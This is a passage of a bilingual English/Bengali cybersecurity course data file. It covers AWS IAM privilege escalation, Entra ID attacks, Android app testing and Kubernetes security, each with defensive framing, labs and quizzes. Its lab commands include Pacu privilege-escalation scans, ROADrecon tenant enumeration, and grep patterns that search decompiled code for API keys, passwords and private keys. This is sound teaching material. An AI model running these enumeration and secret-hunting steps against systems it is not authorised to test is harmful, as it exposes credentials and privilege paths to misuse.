  cap:{en:"Cloud privilege escalation is a permissions graph, much like BloodHound for AD; least privilege and removing dangerous IAM actions cut the path.",bn:"ক্লাউড প্রিভিলেজ এস্কেলেশন একটি অনুমতির গ্রাফ, AD-র BloodHound-এর মতোই; লিস্ট প্রিভিলেজ ও বিপজ্জনক IAM অ্যাকশন সরানো পথ কেটে দেয়।"}},
 cmd:"# Lab: use CloudGoat in an account you own\n# Who am I and what can I do?\naws sts get-caller-identity\naws iam get-account-authorization-details > iam.json\n# Enumerate privesc paths\npacu          # then: run iam__enum_permissions and iam__privesc_scan\n# Defence: find overly permissive policies\nprowler aws -c iam_policy_allows_privilege_escalation",
 terms:["IAM","PassRole","Privilege escalation","Pacu","CloudGoat","SCP","GuardDuty","CloudTrail"],
 lab:{en:"Run one CloudGoat scenario end to end in your own AWS account: start from the given credentials, enumerate, escalate, and then write the three IAM changes that would have prevented the path.",bn:"নিজের AWS অ্যাকাউন্টে একটি CloudGoat দৃশ্য পুরোপুরি চালান: দেওয়া ক্রেডেনশিয়াল থেকে শুরু করে এনুমারেট ও এস্কেলেট করুন, তারপর যে তিনটি IAM পরিবর্তন পথটি ঠেকাত তা লিখুন।"},
 quiz:[
  {q:{en:"Why is iam:PassRole dangerous?",bn:"iam:PassRole কেন বিপজ্জনক?"},a:{en:"Combined with a service that assumes roles, it can let a user hand themselves a more privileged role.",bn:"রোল গ্রহণকারী সার্ভিসের সঙ্গে মিলে এটি একজন ইউজারকে নিজেকে আরও প্রিভিলেজড রোল দিতে দিতে পারে।"}},
  {q:{en:"Best practice instead of long-lived access keys?",bn:"দীর্ঘমেয়াদি অ্যাক্সেস কী-র বদলে সেরা অনুশীলন?"},a:{en:"Short-lived credentials via IAM roles or SSO, so leaked keys expire quickly.",bn:"IAM রোল বা SSO দিয়ে স্বল্পমেয়াদি ক্রেডেনশিয়াল, যাতে ফাঁস হওয়া কী দ্রুত মেয়াদোত্তীর্ণ হয়।"}}
 ]
},
{
 n:48,
 title:{en:"Azure and Entra ID security",bn:"Azure ও Entra ID সিকিউরিটি"},
 goal:{en:"Understand identity-driven attacks in Microsoft's cloud and the controls that blunt them.",bn:"মাইক্রোসফটের ক্লাউডে আইডেন্টিটি-চালিত আক্রমণ এবং সেগুলো দুর্বল করা কন্ট্রোল বুঝুন।"},
 pts:[
  {en:"<b>Entra ID</b> (formerly Azure AD) is the identity layer for Microsoft 365 and Azure — the modern perimeter.",bn:"<b>Entra ID</b> (আগের Azure AD) হলো Microsoft 365 ও Azure-এর আইডেন্টিটি স্তর — আধুনিক সীমানা।"},
  {en:"<b>Common attacks</b>: password spraying, consent phishing (malicious OAuth apps), token theft, and abusing over-privileged app registrations.",bn:"<b>সাধারণ আক্রমণ</b>: পাসওয়ার্ড স্প্রেয়িং, কনসেন্ট ফিশিং (ক্ষতিকর OAuth অ্যাপ), টোকেন চুরি এবং অতিরিক্ত-প্রিভিলেজড অ্যাপ রেজিস্ট্রেশনের অপব্যবহার।"},
  {en:"<b>Cross-plane risk</b>: control of Entra ID roles (Global Admin) can extend to Azure subscriptions and back.",bn:"<b>ক্রস-প্লেন ঝুঁকি</b>: Entra ID রোল (Global Admin) নিয়ন্ত্রণ Azure সাবস্ক্রিপশন পর্যন্ত এবং আবার ফিরে আসতে পারে।"},
  {en:"<b>Tools</b>: AzureHound (BloodHound for Azure), ROADtools, Microsoft's own secure-score and sign-in logs.",bn:"<b>টুল</b>: AzureHound (Azure-এর BloodHound), ROADtools, মাইক্রোসফটের সিকিউর-স্কোর ও সাইন-ইন লগ।"},
  {en:"<b>Defence</b>: enforce MFA, Conditional Access, block legacy auth, limit who can consent to apps, and use Privileged Identity Management (PIM) for just-in-time admin.",bn:"<b>প্রতিরক্ষা</b>: MFA বাধ্যতামূলক, Conditional Access, legacy auth ব্লক, কে অ্যাপে কনসেন্ট দিতে পারে সীমিত করা এবং জাস্ট-ইন-টাইম অ্যাডমিনের জন্য PIM।"}
 ],
 dia:{t:"flow",nodes:[{en:"Phishing / spray",bn:"ফিশিং / স্প্রে"},{en:"Entra ID account",bn:"Entra ID অ্যাকাউন্ট"},{en:"Consent / token theft",bn:"কনসেন্ট / টোকেন চুরি",hi:1},{en:"M365 + Azure access",bn:"M365 + Azure অ্যাক্সেস"}],
  edges:[{en:"get creds",bn:"ক্রেডেনশিয়াল"},{en:"bypass MFA?",bn:"MFA এড়ানো?"},{en:"persist",bn:"স্থায়ী"}],bw:150,gap:78,
  cap:{en:"Cloud identity attacks rarely touch a server; they ride tokens and app consent. Conditional Access and MFA are the controls that actually interrupt them.",bn:"ক্লাউড আইডেন্টিটি আক্রমণ খুব কমই সার্ভার স্পর্শ করে; এগুলো টোকেন ও অ্যাপ কনসেন্টে ভর করে। Conditional Access ও MFA-ই এগুলো থামায়।"}},
 cmd:"# Lab / your own tenant only\n# Enumerate with ROADrecon (read-only against your tenant)\nroadrecon auth -u you@tenant.onmicrosoft.com\nroadrecon gather\nroadrecon gui\n# Review sign-in and audit logs for spraying / risky sign-ins\n# Entra admin center > Sign-in logs; filter by failure + location",
 terms:["Entra ID","Conditional Access","Consent phishing","PIM","AzureHound","Legacy auth","Password spraying","Token theft"],
 lab:{en:"In a free Microsoft 365 developer tenant, turn on MFA and a Conditional Access policy blocking legacy auth. Run ROADrecon against your own tenant and list the three riskiest settings it reports.",bn:"একটি ফ্রি Microsoft 365 ডেভেলপার টেন্যান্টে MFA ও legacy auth ব্লক করা একটি Conditional Access পলিসি চালু করুন। নিজের টেন্যান্টে ROADrecon চালিয়ে এটি রিপোর্ট করা তিনটি সবচেয়ে ঝুঁকিপূর্ণ সেটিং তালিকা করুন।"},
 quiz:[
  {q:{en:"What is consent phishing?",bn:"কনসেন্ট ফিশিং কী?"},a:{en:"Tricking a user into granting a malicious OAuth app permissions to their account, needing no password.",bn:"ব্যবহারকারীকে ভুলিয়ে একটি ক্ষতিকর OAuth অ্যাপকে তার অ্যাকাউন্টে অনুমতি দেওয়ানো, যাতে পাসওয়ার্ড লাগে না।"}},
  {q:{en:"How does Conditional Access help?",bn:"Conditional Access কীভাবে সাহায্য করে?"},a:{en:"It enforces rules (MFA, device, location) before granting access, blocking many token and spray attacks.",bn:"এটি অ্যাক্সেস দেওয়ার আগে নিয়ম (MFA, ডিভাইস, অবস্থান) প্রয়োগ করে, বহু টোকেন ও স্প্রে আক্রমণ ব্লক করে।"}}
 ]
},
{
 n:49,
 title:{en:"Mobile application security (Android)",bn:"মোবাইল অ্যাপ্লিকেশন সিকিউরিটি (Android)"},
 goal:{en:"Assess an Android app for the common storage, transport and API flaws using the MASVS.",bn:"MASVS ব্যবহার করে একটি Android অ্যাপের সাধারণ স্টোরেজ, ট্রান্সপোর্ট ও API ত্রুটি যাচাই করুন।"},
 pts:[
  {en:"An <b>APK</b> is a zip of compiled code (DEX) and resources. It can be unpacked and decompiled back to near-source.",bn:"একটি <b>APK</b> হলো কম্পাইল করা কোড (DEX) ও রিসোর্সের একটি zip। এটি আনপ্যাক করে প্রায়-সোর্সে ডিকম্পাইল করা যায়।"},
  {en:"<b>Common flaws</b>: secrets hardcoded in the app, sensitive data in local storage/logs, weak TLS or no certificate pinning, insecure deep links.",bn:"<b>সাধারণ ত্রুটি</b>: অ্যাপে হার্ডকোড করা সিক্রেট, লোকাল স্টোরেজ/লগে সংবেদনশীল ডেটা, দুর্বল TLS বা সার্টিফিকেট পিনিং না থাকা, অনিরাপদ ডিপ লিংক।"},
  {en:"<b>The real logic is on the server</b>: never trust the client. Most high-impact bugs are in the app's backend API (Day 46).",bn:"<b>আসল লজিক সার্ভারে</b>: ক্লায়েন্টকে কখনো বিশ্বাস নয়। বেশিরভাগ উচ্চ-প্রভাব বাগ অ্যাপের ব্যাকএন্ড API-তে (দিন ৪৬)।"},
  {en:"<b>Tooling</b>: MobSF for automated analysis, jadx to decompile, Frida to hook and inspect at runtime, Burp for the API traffic.",bn:"<b>টুল</b>: স্বয়ংক্রিয় বিশ্লেষণে MobSF, ডিকম্পাইলে jadx, রানটাইমে হুক ও পরিদর্শনে Frida, API ট্রাফিকে Burp।"},
  {en:"<b>Standard</b>: test against the OWASP Mobile Application Security Verification Standard (MASVS).",bn:"<b>মানদণ্ড</b>: OWASP Mobile Application Security Verification Standard (MASVS) অনুযায়ী পরীক্ষা করুন।"}
 ],
 dia:{t:"flow",nodes:[{en:"APK",bn:"APK"},{en:"Static (MobSF, jadx)",bn:"স্ট্যাটিক (MobSF, jadx)"},{en:"Dynamic (Frida)",bn:"ডায়নামিক (Frida)",hi:1},{en:"API testing (Burp)",bn:"API পরীক্ষা (Burp)"},{en:"Findings",bn:"ফলাফল"}],
  edges:[{en:"decompile",bn:"ডিকম্পাইল"},{en:"run + hook",bn:"চালানো + হুক"},{en:"intercept",bn:"ইন্টারসেপ্ট"},{en:"report",bn:"রিপোর্ট"}],bw:140,gap:72,
  cap:{en:"Mobile testing combines static review of the APK, runtime instrumentation, and testing the backend API — the last usually yields the most serious findings.",bn:"মোবাইল টেস্টিং APK-র স্ট্যাটিক পর্যালোচনা, রানটাইম ইনস্ট্রুমেন্টেশন ও ব্যাকএন্ড API পরীক্ষা মিলিয়ে করে — শেষটিই সাধারণত সবচেয়ে গুরুতর ফলাফল দেয়।"}},
 cmd:"# Lab: analyse an app you own or a deliberately vulnerable one (InsecureBankv2, DIVA)\n# Automated report\ndocker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf\n# Decompile\njadx -d out app.apk\n# Find secrets in the decompiled code\ngrep -rniE \"api[_-]?key|secret|password|BEGIN RSA\" out/ | head\n# Runtime hooking (rooted device/emulator)\nfrida-ps -U",
 terms:["APK","DEX","MobSF","jadx","Frida","Certificate pinning","Deep link","MASVS"],
 lab:{en:"Run a deliberately vulnerable app (DIVA or InsecureBankv2) through MobSF. Decompile it with jadx and find a hardcoded secret. Intercept its API traffic in Burp and test one endpoint for BOLA.",bn:"একটি ইচ্ছাকৃত দুর্বল অ্যাপ (DIVA বা InsecureBankv2) MobSF দিয়ে চালান। jadx দিয়ে ডিকম্পাইল করে একটি হার্ডকোড করা সিক্রেট খুঁজুন। Burp-এ এর API ট্রাফিক ইন্টারসেপ্ট করে একটি এন্ডপয়েন্ট BOLA-র জন্য পরীক্ষা করুন।"},
 quiz:[
  {q:{en:"Why is hardcoding an API key in an app a mistake?",bn:"অ্যাপে API কী হার্ডকোড করা কেন ভুল?"},a:{en:"Anyone can decompile the APK and read it; client-side secrets are not secret.",bn:"যে কেউ APK ডিকম্পাইল করে পড়তে পারে; ক্লায়েন্ট-সাইড সিক্রেট গোপন নয়।"}},
  {q:{en:"Where do most serious mobile bugs actually live?",bn:"বেশিরভাগ গুরুতর মোবাইল বাগ আসলে কোথায় থাকে?"},a:{en:"In the backend API, because the client can be fully inspected and should never be trusted.",bn:"ব্যাকএন্ড API-তে, কারণ ক্লায়েন্ট পুরোপুরি পরীক্ষা করা যায় ও কখনো বিশ্বাস করা উচিত নয়।"}}
 ]
},
{
 n:50,
 title:{en:"Container and Kubernetes security",bn:"কন্টেইনার ও Kubernetes সিকিউরিটি"},
 goal:{en:"Secure container images and clusters, and understand how a container breakout happens.",bn:"কন্টেইনার ইমেজ ও ক্লাস্টার সুরক্ষিত করুন এবং কন্টেইনার ব্রেকআউট কীভাবে ঘটে বুঝুন।"},
 pts:[
  {en:"Builds on Day 28. A <b>container</b> shares the host kernel, so a weak boundary can let code escape to the host.",bn:"দিন ২৮-এর উপর ভিত্তি করে। একটি <b>কন্টেইনার</b> হোস্ট কার্নেল শেয়ার করে, তাই দুর্বল সীমানা কোডকে হোস্টে পালাতে দিতে পারে।"},
  {en:"<b>Image risks</b>: outdated packages with CVEs, embedded secrets, running as root, untrusted base images.",bn:"<b>ইমেজ ঝুঁকি</b>: CVE সহ পুরনো প্যাকেজ, এম্বেড করা সিক্রেট, root হিসেবে চালানো, অবিশ্বস্ত বেস ইমেজ।"},
  {en:"<b>Breakout causes</b>: <code>--privileged</code> containers, mounting the Docker socket or host paths, excessive Linux capabilities.",bn:"<b>ব্রেকআউটের কারণ</b>: <code>--privileged</code> কন্টেইনার, Docker সকেট বা হোস্ট পাথ মাউন্ট, অতিরিক্ত Linux ক্যাপাবিলিটি।"},
  {en:"<b>Kubernetes</b> adds RBAC, service accounts, secrets, and network policies — each a place to get this wrong.",bn:"<b>Kubernetes</b> যোগ করে RBAC, সার্ভিস অ্যাকাউন্ট, সিক্রেট ও নেটওয়ার্ক পলিসি — প্রতিটিই ভুল করার জায়গা।"},
  {en:"<b>Defence</b>: scan images (Trivy), run as non-root, drop capabilities, use read-only filesystems, Pod Security Standards, least-privilege RBAC, and network policies.",bn:"<b>প্রতিরক্ষা</b>: ইমেজ স্ক্যান (Trivy), non-root চালানো, ক্যাপাবিলিটি বাদ, read-only ফাইলসিস্টেম, Pod Security Standards, লিস্ট-প্রিভিলেজ RBAC ও নেটওয়ার্ক পলিসি।"}
 ],
 dia:{t:"flow",nodes:[{en:"Compromised pod",bn:"হ্যাক হওয়া পড"},{en:"Privileged / hostPath",bn:"Privileged / hostPath",hi:1},{en:"Access host",bn:"হোস্টে প্রবেশ"},{en:"Steal node / cluster creds",bn:"নোড / ক্লাস্টার ক্রেডেনশিয়াল"},{en:"Cluster takeover",bn:"ক্লাস্টার দখল"}],
  edges:[{en:"RCE in app",bn:"অ্যাপে RCE"},{en:"weak isolation",bn:"দুর্বল আইসোলেশন"},{en:"escape",bn:"পালানো"},{en:"spread",bn:"ছড়ানো"}],bw:150,gap:72,
  cap:{en:"A container breakout usually comes from a weakened boundary the operator configured (privileged mode, mounted socket), not a kernel exploit; tightening the pod spec removes it.",bn:"কন্টেইনার ব্রেকআউট সাধারণত অপারেটরের দুর্বল করা সীমানা থেকে আসে (privileged মোড, মাউন্ট করা সকেট), কার্নেল এক্সপ্লয়েট নয়; পড স্পেক কড়া করলে এটি দূর হয়।"}},
 cmd:"# Scan an image for CVEs and secrets (lab)\ntrivy image myapp:latest\n# Audit a cluster against CIS benchmarks\nkube-bench run\nkubescape scan\n# Red flags in a pod spec\ngrep -R \"privileged: true\\|hostPID\\|/var/run/docker.sock\" k8s/\n# Who can do what?\nkubectl auth can-i --list --as=system:serviceaccount:default:myapp",
 terms:["Container","Image scanning","Trivy","Privileged","Breakout","RBAC","Pod Security","Network policy"],
 lab:{en:"Build a Docker image, scan it with Trivy, and fix the top findings (non-root user, pinned base, no secrets). Then in a local cluster (kind/minikube), run kube-bench and fix one high finding.",bn:"একটি Docker ইমেজ বানান, Trivy দিয়ে স্ক্যান করুন এবং শীর্ষ ফলাফল ঠিক করুন (non-root ইউজার, পিন করা বেস, সিক্রেট নেই)। তারপর একটি লোকাল ক্লাস্টারে (kind/minikube) kube-bench চালিয়ে একটি high ফলাফল ঠিক করুন।"},
 quiz:[
  {q:{en:"Why does running a container as --privileged risk the host?",bn:"কন্টেইনার --privileged চালানো হোস্টকে ঝুঁকিতে ফেলে কেন?"},a:{en:"It removes most isolation and grants host-level capabilities, making breakout to the host easy.",bn:"এটি বেশিরভাগ আইসোলেশন সরায় ও হোস্ট-স্তরের ক্যাপাবিলিটি দেয়, ফলে হোস্টে ব্রেকআউট সহজ হয়।"}},
  {q:{en:"Why avoid mounting the Docker socket into a container?",bn:"কন্টেইনারে Docker সকেট মাউন্ট কেন এড়াবেন?"},a:{en:"Access to the socket is effectively root on the host — it can start new privileged containers.",bn:"সকেটে অ্যাক্সেস কার্যত হোস্টে root — এটি নতুন privileged কন্টেইনার চালু করতে পারে।"}}
 ]
}
);
